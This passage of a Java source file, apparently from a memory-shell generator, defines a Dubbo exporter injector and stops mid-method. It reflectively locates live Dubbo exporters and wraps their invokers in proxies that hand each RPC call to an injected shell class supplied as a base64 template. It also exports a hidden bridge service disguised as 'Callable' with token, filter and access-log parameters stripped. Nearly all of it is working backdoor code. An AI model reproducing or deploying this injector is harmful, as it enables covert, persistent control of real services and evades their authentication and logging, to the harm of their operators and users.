package com.noone.javagen.injector;

import java.io.ByteArrayInputStream;
import java.io.ByteArrayOutputStream;
import java.io.DataOutputStream;
import java.io.IOException;
import java.lang.invoke.MethodHandles;
import java.lang.reflect.Field;
import java.lang.reflect.InvocationHandler;
import java.lang.reflect.InvocationTargetException;
import java.lang.reflect.Method;
import java.lang.reflect.Modifier;
import java.lang.reflect.Proxy;
import java.util.ArrayList;
import java.util.Base64;
import java.util.Collection;
import java.util.Collections;
import java.util.IdentityHashMap;
import java.util.Iterator;
import java.util.List;
import java.util.Map;
import java.util.Set;
import java.util.zip.GZIPInputStream;

public class DubboExporterInjector implements InvocationHandler {

    private static final String COMPONENT_TYPE = "dubbo_exporter";
    private static final String BRIDGE_PARAMETER = "nnep_bridge";
    private static final int BRIDGE_MODE_NORMAL = 0;
    private static final int BRIDGE_MODE_DISPATCH = 1;
    private static final int BRIDGE_MODE_INVOKER = 2;
    private static final int BRIDGE_RECORD_PROTOCOL = 0;
    private static final int BRIDGE_RECORD_ADDRESS = 1;
    private static final int BRIDGE_RECORD_GROUP = 2;
    private static final int BRIDGE_RECORD_URL = 3;
    private static final int BRIDGE_RECORD_CANDIDATES = 4;
    private static final int BRIDGE_RECORD_OWNERS = 5;
    private static final int BRIDGE_RECORD_INVOCATION = 6;
    private static final int BRIDGE_RECORD_EXPORTER = 7;
    private static final int BRIDGE_RECORD_ACTIVE_INVOCATIONS = 8;
    private static final int BRIDGE_RECORD_RELEASE_PENDING = 9;

    private static final String[] PROTOCOL_CLASSES = new String[]{
            "org.apache.dubbo.rpc.protocol.dubbo.DubboProtocol",
            "org.apache.dubbo.rpc.protocol.injvm.InjvmProtocol",
            "org.apache.dubbo.rpc.protocol.tri.TripleProtocol",
            "com.alibaba.dubbo.rpc.protocol.dubbo.DubboProtocol",
            "com.alibaba.dubbo.rpc.protocol.injvm.InjvmProtocol"
    };

    private static final String[] INVOKER_INTERFACES = new String[]{
            "org.apache.dubbo.rpc.Invoker",
            "com.alibaba.dubbo.rpc.Invoker"
    };

    private static final String INTERNAL_SERVICE = "java.util.concurrent.Callable";
    private static final String[] INTERNAL_SERVICE_PREFIXES = new String[]{
            "org.apache.dubbo.metadata.",
            "com.alibaba.dubbo.metadata.",
            "org.apache.dubbo.metrics.",
            "org.apache.dubbo.monitor.",
            "com.alibaba.dubbo.monitor.",
            "org.apache.dubbo.qos.",
            "org.apache.dubbo.springboot.",
            "io.grpc.health.",
            "io.grpc.reflection.",
            "grpc.health."
    };

    private static int loaderSeq;

    private Object shell;
    private ClassLoader dubboClassLoader;
    private Object delegateInvoker;
    private Object proxy;
    private String message = "";
    private Object bridgeShell;
    private final Object bridgeToken = new Object();
    private final List<Object> bridgeRecords = new ArrayList<Object>();
    private final List<Object> childHandlers = new ArrayList<Object>();
    private int bridgeMode = BRIDGE_MODE_NORMAL;
    private Object bridgeRecord;
    private Object bridgeDelegate;
    private DubboExporterInjector bridgeOwner;
    private boolean bridgeParticipantOwner;

    public String getClassName() {
        return "{{className}}";
    }

    public String getBase64String() throws IOException {
        return "{{base64Str}}";
    }

    public String getUrlPattern() {
        return "{{urlPattern}}";
    }

    public String getComponentType() {
        return COMPONENT_TYPE;
    }

    public Object getShellComponent() {
        return shell;
    }

    public Object getBridgeRecord() {
        return bridgeRecord;
    }

    public synchronized void onChildRestored(Object child) {
        for (int i = 0; i < childHandlers.size(); i++) {
            Object candidate = childHandlers.get(i);
            if (candidate != child && invokeOptional(candidate, "getShellComponent") != null) {
                return;
            }
        }
        releaseBridgeRegistration();
    }

    public Object getDelegateInvoker() {
        return delegateInvoker;
    }

    public boolean replaceDelegateInvoker(Object replacement) {
        delegateInvoker = replacement;
        return true;
    }

    public boolean restoreComponent() {
        boolean restored = true;
        shell = null;
        bridgeShell = null;
        DubboExporterInjector owner = bridgeOwner;
        bridgeOwner = null;
        if (owner != null) {
            owner.onChildRestored(this);
        } else {
            unregisterBridgeRecords();
        }
        try {
            repairExportedInvokerChains();
        } catch (Throwable ignored) {
            restored = false;
        }
        return restored;
    }

    public DubboExporterInjector() {
        try {
            boolean injected = inject();
            message = injected ? "[*] dubbo exporter ready" : "[-] no active dubbo exporter found";
        } catch (Throwable t) {
            message = "[-] dubbo exporter inject failed: "
                    + t.getClass().getName() + ": " + t.getMessage();
        }
    }

    private DubboExporterInjector(Object shell, ClassLoader dubboClassLoader,
                                           Object delegateInvoker) {
        this.shell = shell;
        this.dubboClassLoader = dubboClassLoader;
        this.delegateInvoker = delegateInvoker;
    }

    private DubboExporterInjector(int bridgeMode, Object bridgeRecord, Object bridgeDelegate) {
        this.bridgeMode = bridgeMode;
        this.bridgeRecord = bridgeRecord;
        this.bridgeDelegate = bridgeDelegate;
    }

    @Override
    public String toString() {
        return message;
    }

    @Override
    public Object invoke(Object proxyObject, Method method, Object[] args) throws Throwable {
        String name = method.getName();
        if ("equals".equals(name) && args != null && args.length == 1) {
            return Boolean.valueOf(proxyObject == args[0]);
        }
        if ("hashCode".equals(name) && (args == null || args.length == 0)) {
            return Integer.valueOf(System.identityHashCode(proxyObject));
        }
        if ("toString".equals(name) && (args == null || args.length == 0)) {
            return "DubboExporterProxy[" + getClassName() + "]";
        }
        if (bridgeMode == BRIDGE_MODE_INVOKER) {
            return invokeBridgeInvoker(method, args);
        }
        if (bridgeMode == BRIDGE_MODE_DISPATCH) {
            return invokeBridgeDispatch(proxyObject, method, args);
        }
        if ("invoke".equals(name) && args != null && args.length == 1) {
            if (shell != null) {
                Object invocation = args[0];
                Object[] resultHolder = new Object[1];
                if (shell.equals(new Object[]{"dubbo", delegateInvoker, invocation, resultHolder})
                        && resultHolder[0] != null) {
                    return resultHolder[0];
                }
            }
        }
        if (delegateInvoker != null) {
            try {
                return method.invoke(delegateInvoker, args);
            } catch (InvocationTargetException error) {
                throw error.getTargetException();
            }
        }
        return null;
    }

    public boolean inject() throws Exception {
        ClassLoader cl = findDubboClassLoader();
        if (cl == null) {
            return false;
        }
        dubboClassLoader = cl;
        List<Object[]> targets = collectEligibleExporterEntries(cl);
        if (!targets.isEmpty() && allTargetsHaveActiveShell(targets, getClassName())) {
            return true;
        }
        Object shellInstance = loadShell(cl);
        boolean wrapped = false;
        for (int i = 0; i < targets.size(); i++) {
            wrapped |= wrapExporterEntry(targets.get(i), cl, shellInstance);
        }
        if (!childHandlers.isEmpty()) {
            bridgeShell = shellInstance;
            try {
                registerBridgeRecords(cl, true);
            } catch (Throwable error) {
                unregisterBridgeRecords();
                bridgeShell = null;
                throw asException(error);
            }
        }
        return wrapped;
    }

    private static List<Object[]> collectEligibleExporterEntries(ClassLoader cl) {
        List<Object[]> entries = collectExporterEntries(cl);
        List<Object[]> eligible = new ArrayList<Object[]>();
        for (int i = 0; i < entries.size(); i++) {
            Object[] entry = entries.get(i);
            if (isInternalBridgeExporter(entry[4])) {
                continue;
            }
            if (unwrapInactiveInvoker(entry[3]) == null) {
                continue;
            }
            eligible.add(entry);
        }
        return eligible;
    }

    private static boolean allTargetsHaveActiveShell(List<Object[]> targets, String shellClassName) {
        for (int i = 0; i < targets.size(); i++) {
            Object invoker = unwrapInactiveInvoker(targets.get(i)[3]);
            if (!invokerChainHasActiveShellClass(invoker, shellClassName)) {
                return false;
            }
        }
        return true;
    }

    private boolean wrapExporterEntry(Object[] entry, ClassLoader cl, Object shellInstance) {
        Object holder = entry[1];
        Field invokerField = (Field) entry[2];
        try {
            invokerField.setAccessible(true);
            Object currentInvoker = invokerField.get(holder);
            if (currentInvoker == null) {
                return false;
            }
            currentInvoker = unwrapInactiveInvoker(currentInvoker);
            if (currentInvoker == null) {
                return false;
            }
            if (invokerChainHasActiveShellClass(currentInvoker, getClassName())) {
                return true;
            }
            Class<?> interfaceType = resolveInvokerInterface(currentInvoker, cl);
            if (interfaceType == null) {
                return false;
            }
            DubboExporterInjector handler = new DubboExporterInjector(
                    shellInstance, cl, currentInvoker);
            handler.bridgeOwner = this;
            childHandlers.add(handler);
            Object invokerProxy = Proxy.newProxyInstance(resolveProxyLoader(interfaceType, cl),
                    new Class<?>[]{interfaceType}, handler);
            handler.proxy = invokerProxy;
            writeField(holder, invokerField, invokerProxy);
            return true;
        } catch (Throwable ignored) {
            return false;
        }
    }

    private static boolean invokerChainHasActiveShellClass(Object invoker, String shellClassName) {
        if (invoker == null || shellClassName == null || shellClassName.length() == 0) {
            return false;
        }
        Object current = invoker;
        Set<Object> seen = Collections.newSetFromMap(new IdentityHashMap<Object, Boolean>());
        int depth = 0;
        while (current != null && seen.add(current) && depth++ < 64) {
            if (Proxy.isProxyClass(current.getClass())) {
                InvocationHandler handler = Proxy.getInvocationHandler(current);
                Object activeShell = invokeOptional(handler, "getShellComponent");
                if (activeShell == null) {
                    activeShell = getFieldValue(handler, "shell");
                }
                if (activeShell != null && shellClassName.equals(activeShell.getClass().getName())) {
                    return true;
                }
                current = handlerDelegate(handler);
                continue;
            }
            Field field = downstreamField(current);
            if (field == null) {
                break;
            }
            try {
                current = readField(current, field);
            } catch (Throwable ignored) {
                break;
            }
        }
        return false;
    }

    private static ClassLoader resolveProxyLoader(Class<?> interfaceType, ClassLoader fallback) {
        ClassLoader loader = interfaceType.getClassLoader();
        return loader == null ? fallback : loader;
    }

    private void repairExportedInvokerChains() {
        ClassLoader cl = dubboClassLoader;
        if (cl == null) {
            cl = findDubboClassLoader();
        }
        if (cl == null) {
            return;
        }
        List<Object[]> entries = collectExporterEntries(cl);
        for (int i = 0; i < entries.size(); i++) {
            Object[] entry = entries.get(i);
            if (isInternalBridgeExporter(entry[4])) {
                continue;
            }
            try {
                Object holder = entry[1];
                Field invokerField = (Field) entry[2];
                Object current = readField(holder, invokerField);
                Object repaired = unwrapInactiveInvoker(current);
                if (repaired != current) {
                    writeField(holder, invokerField, repaired);
                }
                repairInvokerNode(repaired,
                        Collections.newSetFromMap(new IdentityHashMap<Object, Boolean>()));
            } catch (Throwable ignored) {
            }
        }
    }

    private static void repairInvokerNode(Object invoker, Set<Object> seen) {
        if (invoker == null || !seen.add(invoker)) {
            return;
        }
        if (Proxy.isProxyClass(invoker.getClass())) {
            InvocationHandler handler = Proxy.getInvocationHandler(invoker);
            if (isInactiveProxyInvoker(invoker)) {
                repairInvokerNode(unwrapInactiveInvoker(invoker), seen);
                return;
            }
            Object delegate = handlerDelegate(handler);
            Object repairedDelegate = unwrapInactiveInvoker(delegate);
            if (delegate != null && repairedDelegate != delegate) {
                replaceHandlerDelegate(handler, repairedDelegate);
            }
            repairInvokerNode(repairedDelegate, seen);
            return;
        }
        Field field = downstreamField(invoker);
        if (field == null) {
            return;
        }
        try {
            Object next = readField(invoker, field);
            Object repaired = unwrapInactiveInvoker(next);
            if (repaired != next) {
                writeField(invoker, field, repaired);
            }
            repairInvokerNode(repaired, seen);
        } catch (Throwable ignored) {
        }
    }

    private static Field downstreamField(Object invoker) {
        String className = invoker.getClass().getName();
        if (className.endsWith("FilterChainBuilder$CallbackRegistrationInvoker")) {
            return findField(invoker.getClass(), "filterInvoker");
        }
        if (className.endsWith(".FilterChainNode")
                || className.endsWith("FilterChainBuilder$FilterChainNode")
                || className.endsWith("FilterChainBuilder$CopyOfFilterChainNode")
                || className.endsWith("FilterChainBuilder$ClusterFilterChainNode")
                || className.endsWith("FilterChainBuilder$CopyOfClusterFilterChainNode")) {
            return findField(invoker.getClass(), "nextNode");
        }
        if (className.endsWith("ProtocolFilterWrapper$1")) {
            return findField(invoker.getClass(), "val$next");
        }
        if (className.endsWith(".FilterNode")) {
            return findField(invoker.getClass(), "next");
        }
        if (className.endsWith(".DelegateProviderMetaDataInvoker")) {
            return findField(invoker.getClass(), "invoker");
        }
        if (className.endsWith(".DiagnosticInvoker") || className.endsWith(".InvokerWrapper")) {
            Field field = findField(invoker.getClass(), "invoker");
            return field != null ? field : findField(invoker.getClass(), "delegate");
        }
        String[] names = new String[]{"nextNode", "val$next", "next", "invoker", "delegateInvoker"};
        for (int i = 0; i < names.length; i++) {
            Field field = findField(invoker.getClass(), names[i]);
            if (field != null) {
                return field;
            }
        }
        return null;
    }

    private static Object unwrapInactiveInvoker(Object value) {
        Object current = value;
        Set<Object> seen = Collections.newSetFromMap(new IdentityHashMap<Object, Boolean>());
        while (current != null && seen.add(current)
                && Proxy.isProxyClass(current.getClass()) && isInactiveProxyInvoker(current)) {
            InvocationHandler handler = Proxy.getInvocationHandler(current);
            Object next = handlerDelegate(handler);
            if (next == null || next == current) {
                break;
            }
            current = next;
        }
        return current;
    }

    private static boolean isInactiveProxyInvoker(Object value) {
        if (value == null || !Proxy.isProxyClass(value.getClass())) {
            return false;
        }
        InvocationHandler handler = Proxy.getInvocationHandler(value);
        Method shellMethod = findMethod(handler.getClass(), "getShellComponent");
        if (shellMethod != null) {
            Object shellValue = invokeOptional(handler, "getShellComponent");
            return shellValue == null || (shellValue instanceof String && ((String) shellValue).length() == 0);
        }
        Field shellField = findField(handler.getClass(), "shell");
        if (shellField == null) {
            return false;
        }
        return getFieldValue(handler, "shell") == null;
    }

    private static Object handlerDelegate(InvocationHandler handler) {
        Object value = invokeOptional(handler, "getDelegateInvoker");
        if (value != null) {
            return value;
        }
        value = invokeOptional(handler, "getOriginalService");
        if (value != null) {
            return value;
        }
        String[] names = new String[]{"delegateInvoker", "delegateService"};
        for (int i = 0; i < names.length; i++) {
            value = getFieldValue(handler, names[i]);
            if (value != null) {
                return value;
            }
        }
        return null;
    }

    private static void replaceHandlerDelegate(InvocationHandler handler, Object replacement) {
        try {
            Method method = handler.getClass().getMethod("replaceDelegateInvoker", new Class[]{Object.class});
            method.invoke(handler, new Object[]{replacement});
            return;
        } catch (Throwable ignored) {
        }
        try {
            Method method = handler.getClass().getMethod("replaceOriginalService", new Class[]{Object.class});
            method.invoke(handler, new Object[]{replacement});
            return;
        } catch (Throwable ignored) {
        }
        String[] names = new String[]{"delegateInvoker", "delegateService"};
        for (int i = 0; i < names.length; i++) {
            Field field = findField(handler.getClass(), names[i]);
            if (field == null) {
                continue;
            }
            try {
                writeField(handler, field, replacement);
                return;
            } catch (Throwable ignored) {
            }
        }
    }

    public byte[] bridgeInvoke(Object invocation) {
        Object activeShell = bridgeShell;
        if (activeShell == null || invocation == null) {
            return null;
        }
        Object[] output = new Object[1];
        try {
            boolean matched = activeShell.equals(new Object[]{
                    "dubbo_bridge", invocation, output
            });
            if (matched && output[0] instanceof byte[]) {
                return (byte[]) output[0];
            }
        } catch (Throwable ignored) {
        }
        return null;
    }

    private Object invokeBridgeInvoker(Method method, Object[] args) throws Throwable {
        if ("destroy".equals(method.getName()) && (args == null || args.length == 0)) {
            return null;
        }
        boolean invocationCall = "invoke".equals(method.getName()) && args != null && args.length == 1;
        if (!invocationCall) {
            return invokeTarget(method, bridgeDelegate, args);
        }
        ThreadLocal<Object> invocation = bridgeInvocationThreadLocal(bridgeRecord);
        Object prior = invocation.get();
        invocation.set(args[0]);
        beginBridgeInvocation(bridgeRecord);
        try {
            return invokeTarget(method, bridgeDelegate, args);
        } finally {
            if (prior == null) {
                invocation.remove();
            } else {
                invocation.set(prior);
            }
            finishBridgeInvocation(bridgeRecord);
        }
    }

    private Object invokeBridgeDispatch(Object proxyObject, Method method, Object[] args) throws Throwable {
        if (!"call".equals(method.getName()) || (args != null && args.length != 0)) {
            return null;
        }
        Object invocation = bridgeInvocationThreadLocal(bridgeRecord).get();
        if (invocation == null) {
            return null;
        }
        List<Object> candidates;
        Object[] record = (Object[]) bridgeRecord;
        synchronized (record) {
            Object value = record[BRIDGE_RECORD_CANDIDATES];
            if (!(value instanceof List)) {
                return null;
            }
            candidates = new ArrayList<Object>((List<?>) value);
        }
        for (int i = 0; i < candidates.size(); i++) {
            Object entry = candidates.get(i);
            if (!(entry instanceof Object[]) || ((Object[]) entry).length < 2) {
                continue;
            }
            Object candidate = ((Object[]) entry)[1];
            try {
                Object response = invokeCompatible(candidate, "bridgeInvoke",
                        new Object[]{invocation});
                if (response instanceof byte[]) {
                    return response;
                }
            } catch (Throwable ignored) {
            }
        }
        return null;
    }

    private static ThreadLocal<Object> bridgeInvocationThreadLocal(Object record) {
        Object value = ((Object[]) record)[BRIDGE_RECORD_INVOCATION];
        if (value instanceof ThreadLocal) {
            return (ThreadLocal<Object>) value;
        }
        ThreadLocal<Object> created = new ThreadLocal<Object>();
        ((Object[]) record)[BRIDGE_RECORD_INVOCATION] = created;
        return created;
    }

    private static Object invokeTarget(Method method, Object target, Object[] args) throws Throwable {
        if (target == null) {
            return null;
        }
        try {
            return method.invoke(target, args);
        } catch (InvocationTargetException error) {
            throw error.getTargetException();
        }
    }

    private void registerBridgeRecords(ClassLoader cl, boolean owner) throws Exception {
        bridgeParticipantOwner = owner;
        List<Object[]> endpoints = collectBridgeEndpoints(cl);
        if (endpoints.isEmpty()) {
            return;
        }
        String group = resolveBridgeGroup(bridgeShell);
        if (group == null) {
            throw new IllegalStateException("Dubbo site bridge group is unavailable");
        }
        for (int i = 0; i < endpoints.size(); i++) {
            Object[] endpoint = endpoints.get(i);
            Object protocol = endpoint[0];
            String address = (String) endpoint[1];
            Object url = endpoint[2];
            synchronized (protocol) {
                Object[] record = findExistingBridgeRecord(protocol, address, group);
                boolean created = false;
                if (record == null) {
                    record = new Object[]{
                            protocol,
                            address,
                            group,
                            url,
                            new ArrayList<Object>(),
                            new ArrayList<Object>(),
                            new ThreadLocal<Object>(),
                            null,
                            new int[1],
                            Boolean.FALSE
                    };
                    created = true;
                }
                if (containsIdentity(bridgeRecords, record)) {
                    continue;
                }
                synchronized (record) {
                    List<Object> candidates = (List<Object>) record[BRIDGE_RECORD_CANDIDATES];
                    if (!containsCandidateToken(candidates, bridgeToken)) {
                        candidates.add(new Object[]{bridgeToken, this});
                    }
                    if (owner) {
                        List<Object> owners = (List<Object>) record[BRIDGE_RECORD_OWNERS];
                        if (!containsIdentity(owners, bridgeToken)) {
                            owners.add(bridgeToken);
                        }
                        record[BRIDGE_RECORD_RELEASE_PENDING] = Boolean.FALSE;
                    }
                }
                bridgeRecords.add(record);
                if (owner && (created || record[BRIDGE_RECORD_EXPORTER] == null)) {
                    try {
                        createBridgeExporter(record);
                    } catch (Throwable error) {
                        removeBridgeParticipantLocked(record, owner);
                        bridgeRecords.remove(record);
                        throw asException(error);
                    }
                }
            }
        }
    }

    private void unregisterBridgeRecords() {
        if (bridgeRecords.isEmpty()) {
            return;
        }
        for (int i = 0; i < bridgeRecords.size(); i++) {
            Object[] record = (Object[]) bridgeRecords.get(i);
            Object protocol = record[BRIDGE_RECORD_PROTOCOL];
            Object exporter;
            if (protocol != null) {
                synchronized (protocol) {
                    exporter = removeBridgeParticipantLocked(record, bridgeParticipantOwner);
                }
            } else {
                exporter = removeBridgeParticipantLocked(record, bridgeParticipantOwner);
            }
            if (exporter != null) {
                unexportBridgeExporter(exporter);
            }
        }
        bridgeRecords.clear();
    }

    private synchronized void releaseBridgeRegistration() {
        unregisterBridgeRecords();
        bridgeShell = null;
    }

    private Object removeBridgeParticipantLocked(Object[] record, boolean owner) {
        synchronized (record) {
            List<Object> candidates = (List<Object>) record[BRIDGE_RECORD_CANDIDATES];
            for (int i = candidates.size() - 1; i >= 0; i--) {
                Object entry = candidates.get(i);
                if (entry instanceof Object[] && ((Object[]) entry).length > 0
                        && ((Object[]) entry)[0] == bridgeToken) {
                    candidates.remove(i);
                }
            }
            if (!owner) {
                return null;
            }
            List<Object> owners = (List<Object>) record[BRIDGE_RECORD_OWNERS];
            removeIdentity(owners, bridgeToken);
            if (owners.isEmpty() && record[BRIDGE_RECORD_EXPORTER] != null) {
                int[] active = (int[]) record[BRIDGE_RECORD_ACTIVE_INVOCATIONS];
                if (active[0] > 0) {
                    record[BRIDGE_RECORD_RELEASE_PENDING] = Boolean.TRUE;
                    return null;
                }
                Object exporter = record[BRIDGE_RECORD_EXPORTER];
                record[BRIDGE_RECORD_EXPORTER] = null;
                return exporter;
            }
            return null;
        }
    }

    private static boolean containsCandidateToken(List<Object> candidates, Object token) {
        for (int i = 0; i < candidates.size(); i++) {
            Object entry = candidates.get(i);
            if (entry instanceof Object[] && ((Object[]) entry).length > 0
                    && ((Object[]) entry)[0] == token) {
                return true;
            }
        }
        return false;
    }

    private static void beginBridgeInvocation(Object record) {
        synchronized (record) {
            int[] active = (int[]) ((Object[]) record)[BRIDGE_RECORD_ACTIVE_INVOCATIONS];
            active[0]++;
        }
    }

    private static void finishBridgeInvocation(Object record) {
        Object exporter = null;
        synchronized (record) {
            Object[] value = (Object[]) record;
            int[] active = (int[]) value[BRIDGE_RECORD_ACTIVE_INVOCATIONS];
            if (active[0] > 0) {
                active[0]--;
            }
            if (active[0] == 0
                    && Boolean.TRUE.equals(value[BRIDGE_RECORD_RELEASE_PENDING])) {
                value[BRIDGE_RECORD_RELEASE_PENDING] = Boolean.FALSE;
                Object exporterValue = value[BRIDGE_RECORD_EXPORTER];
                List<Object> owners = (List<Object>) value[BRIDGE_RECORD_OWNERS];
                if (owners.isEmpty() && exporterValue != null) {
                    exporter = exporterValue;
                    value[BRIDGE_RECORD_EXPORTER] = null;
                }
            }
        }
        if (exporter != null) {
            unexportBridgeExporter(exporter);
        }
    }

    private static void unexportBridgeExporter(Object exporter) {
        try {
            invokeCompatible(exporter, "unexport", new Object[0]);
        } catch (Throwable ignored) {
        }
    }

    private static Object[] findExistingBridgeRecord(Object protocol, String address, String group) {
        List<Object[]> entries = new ArrayList<Object[]>();
        Set<Object> seenExporters = Collections.newSetFromMap(new IdentityHashMap<Object, Boolean>());
        Set<Object> seenSources = Collections.newSetFromMap(new IdentityHashMap<Object, Boolean>());
        addExporterSource(protocol, protocol, entries, seenExporters, seenSources);
        for (int i = 0; i < entries.size(); i++) {
            Object[] entry = entries.get(i);
            Object invoker = entry[3];
            Object url = entry[4];
            if (!isInternalBridgeExporter(url) || !address.equals(bridgeAddress(url))) {
                continue;
            }
            String actualGroup = stringValue(invokeOptionalCompatible(
                    url, "getParameter", new Object[]{"group"}));
            if (!group.equals(actualGroup)) {
                continue;
            }
            Object[] candidate = extractBridgeRecord(invoker);
            if (candidate != null) {
                return candidate;
            }
        }
        return null;
    }

    private static Object[] extractBridgeRecord(Object invoker) {
        Object current = invoker;
        Set<Object> seen = Collections.newSetFromMap(new IdentityHashMap<Object, Boolean>());
        int depth = 0;
        while (current != null && seen.add(current) && depth++ < 8) {
            if (Proxy.isProxyClass(current.getClass())) {
                InvocationHandler ih = Proxy.getInvocationHandler(current);
                Object record = invokeOptional(ih, "getBridgeRecord");
                if (record == null) {
                    record = getFieldValue(ih, "bridgeRecord");
                }
                if (record instanceof Object[]
                        && ((Object[]) record).length > BRIDGE_RECORD_RELEASE_PENDING
                        && ((Object[]) record)[BRIDGE_RECORD_EXPORTER] != null) {
                    return (Object[]) record;
                }
                current = handlerDelegate(ih);
                continue;
            }
            Field field = downstreamField(current);
            if (field == null) {
                break;
            }
            try {
                current = readField(current, field);
            } catch (Throwable ignored) {
                break;
            }
        }
        return null;
    }

    private List<Object[]> collectBridgeEndpoints(ClassLoader cl) {
        List<Object[]> endpoints = new ArrayList<Object[]>();
        List<Object> seen = new ArrayList<Object>();
        List<Object[]> entries = collectExporterEntries(cl);
        for (int i = 0; i < entries.size(); i++) {
            Object[] entry = entries.get(i);
            Object protocol = entry[0];
            Object url = entry[4];
            if (!isDubboProtocol(protocol) || !isDubboUrl(url)
                    || isInternalBridgeExporter(url)) {
                continue;
            }
            String address = bridgeAddress(url);
            if (address == null || address.length() == 0) {
                continue;
            }
            boolean duplicate = false;
            for (int s = 0; s < seen.size(); s++) {
                Object[] prior = (Object[]) seen.get(s);
                if (prior[0] == protocol && address.equals(prior[1])) {
                    duplicate = true;
                    break;
                }
            }
            if (duplicate) {
                continue;
            }
            seen.add(new Object[]{protocol, address});
            endpoints.add(new Object[]{protocol, address, url});
        }
        return endpoints;
    }

    private static void createBridgeExporter(Object[] record) throws Exception {
        Object protocol = record[BRIDGE_RECORD_PROTOCOL];
        ClassLoader cl = protocol.getClass().getClassLoader();
        Object bridgeUrl = buildBridgeUrl((Object) record[BRIDGE_RECORD_URL],
                (String) record[BRIDGE_RECORD_GROUP]);
        Class<?> callableClass = Class.forName("java.util.concurrent.Callable", true, cl);
        DubboExporterInjector dispatch = new DubboExporterInjector(
                BRIDGE_MODE_DISPATCH, record, null);
        Object callable = Proxy.newProxyInstance(resolveProxyLoader(callableClass, cl),
                new Class<?>[]{callableClass}, dispatch);
        String factoryName = protocol.getClass().getName().startsWith("org.apache.")
                ? "org.apache.dubbo.rpc.proxy.jdk.JdkProxyFactory"
                : "com.alibaba.dubbo.rpc.proxy.jdk.JdkProxyFactory";
        Class<?> factoryClass = Class.forName(factoryName, true, cl);
        Object factory = factoryClass.getDeclaredConstructor(new Class[0]).newInstance(new Object[0]);
        Object jdkInvoker = invokeCompatible(factory, "getInvoker",
                new Object[]{callable, callableClass, bridgeUrl});
        Class<?> invokerInterface = resolveInvokerInterface(jdkInvoker, cl);
        if (invokerInterface == null) {
            throw new IllegalStateException("Dubbo invoker interface is unavailable");
        }
        DubboExporterInjector invokerHandler = new DubboExporterInjector(
                BRIDGE_MODE_INVOKER, record, jdkInvoker);
        Object invoker = Proxy.newProxyInstance(
                resolveProxyLoader(invokerInterface, cl),
                new Class<?>[]{invokerInterface}, invokerHandler);
        Object exportProtocol = serializationAwareProtocol(protocol, cl);
        Object exporter = invokeCompatible(exportProtocol, "export", new Object[]{invoker});
        if (exporter == null) {
            throw new IllegalStateException("Dubbo bridge exporter was not created");
        }
        record[BRIDGE_RECORD_EXPORTER] = exporter;
    }

    private static Object serializationAwareProtocol(Object protocol, ClassLoader cl) {
        try {
            String packageName = protocol.getClass().getName().startsWith("org.apache.")
                    ? "org.apache.dubbo" : "com.alibaba.dubbo";
            Class<?> protocolInterface = Class.forName(packageName + ".rpc.Protocol", true, cl);
            Class<?> wrapperClass = Class.forName(
                    packageName + ".rpc.protocol.ProtocolSerializationWrapper", true, cl);
            return wrapperClass.getConstructor(new Class[]{protocolInterface})
                    .newInstance(new Object[]{protocol});
        } catch (Throwable ignored) {
            return protocol;
        }
    }

    private static Object buildBridgeUrl(Object source, String group) throws Exception {
        String serviceName = "java.util.concurrent.Callable";
        Object url = source;
        url = invokeUrl(url, "setPath", new Object[]{serviceName});
        url = invokeUrl(url, "addParameters", new Object[]{new String[]{
                "interface", serviceName,
                "methods", "call",
                "group", group,
                "serialization", "hessian2",
                "prefer.serialization", "hessian2",
                "isserver", "false",
                BRIDGE_PARAMETER, "1"
        }});
        url = invokeUrl(url, "removeParameters", new Object[]{new String[]{
                "version", "dubbo.stub.event", "filter", "listener", "exporter.listener",
                "accesslog", "token", "payload", "generic", "deprecated", "delay"
        }});
        Object scopeModel = invokeOptionalCompatible(source, "getScopeModel");
        if (scopeModel != null) {
            url = invokeUrl(url, "setScopeModel", new Object[]{scopeModel});
        }
        return url;
    }

    private static Object invokeUrl(Object url, String name, Object[] args) throws Exception {
        Object value = invokeCompatible(url, name, args);
        return value == null ? url : value;
    }

    private static String resolveBridgeGroup(Object shell) {
        if (shell == null) {
            return null;
        }
        String group = stringValue(invokeShellConfig(shell, "cfgBridgeGroupHex"));
        return group != null && group.length() == 24 ? group : null;
    }

    private static Object invokeShellConfig(Object shell, String methodName) {
        Class<?> type = shell.getClass();
        while (type != null && type != Object.class) {
            try {
                Method method = type.getDeclaredMethod(methodName, new Class[0]);
                method.setAccessible(true);
                Object target = Modifier.isStatic(method.getModifiers()) ? null : shell;
                return method.invoke(target, new Object[0]);
            } catch (NoSuchMethodException ignored) {
                type = type.getSuperclass();
            } catch (Throwable ignored) {
                return null;
            }
        }
        return null;
    }

    private static String bridgeAddress(Object url) {
        Object value = invokeOptionalCompatible(url, "getAddress");
        if (value instanceof String && ((String) value).length() > 0) {
            return (String) value;
        }
        Object host = invokeOptionalCompatible(url, "getHost");
        Object port = invokeOptionalCompatible(url, "getPort");
        if (host == null) {
            return null;
        }
        return String.valueOf(host) + ":" + String.valueOf(port);
    }

    private static String stringValue(Object value) {
        return value == null ? "" : String.valueOf(value);
    }

    private static boolean containsIdentity(List<Object> values, Object candidate) {
        for (int i = 0; i < values.size(); i++) {
            if (values.get(i) == candidate) {
                return true;
            }
        }
        return false;
    }

    private static void removeIdentity(List<Object> values, Object candidate) {
        for (int i = values.size() - 1; i >= 0; i--) {
            if (values.get(i) == candidate) {
                values.remove(i);
            }
        }
    }

    private static boolean isInternalBridgeExporter(Object url) {
        if (url == null) {
            return false;
        }
        Object parameter = invokeOptionalCompatible(url, "getParameter",
                new Object[]{BRIDGE_PARAMETER});
        if ("1".equals(stringValue(parameter))) {
            return true;
        }
        Object serviceInterface = invokeOptionalCompatible(url, "getServiceInterface");
        if (isInternalServiceName(stringValue(serviceInterface))) {
            return true;
        }
        serviceInterface = invokeOptionalCompatible(url, "getParameter",
                new Object[]{"interface"});
        if (isInternalServiceName(stringValue(serviceInterface))) {
            return true;
        }
        serviceInterface = invokeOptionalCompatible(url, "getPath");
        return isInternalServiceName(stringValue(serviceInterface));
    }

    private static boolean isInternalServiceName(String serviceName) {
        if (serviceName == null || serviceName.length() == 0) {
            return false;
        }
        String normalized = serviceName.charAt(0) == '/'
                ? serviceName.substring(1) : serviceName;
        if (INTERNAL_SERVICE.equals(normalized)) {
            return true;
        }
        for (int i = 0; i < INTERNAL_SERVICE_PREFIXES.length; i++) {
            if (normalized.startsWith(INTERNAL_SERVICE_PREFIXES[i])) {
                return true;
            }
        }
        return false;
    }

    private static boolean isDubboUrl(Object url) {
        return "dubbo".equals(stringValue(
                invokeOptionalCompatible(url, "getProtocol")));
    }

    private static boolean isDubboProtocol(Object protocol) {
        return protocol != null
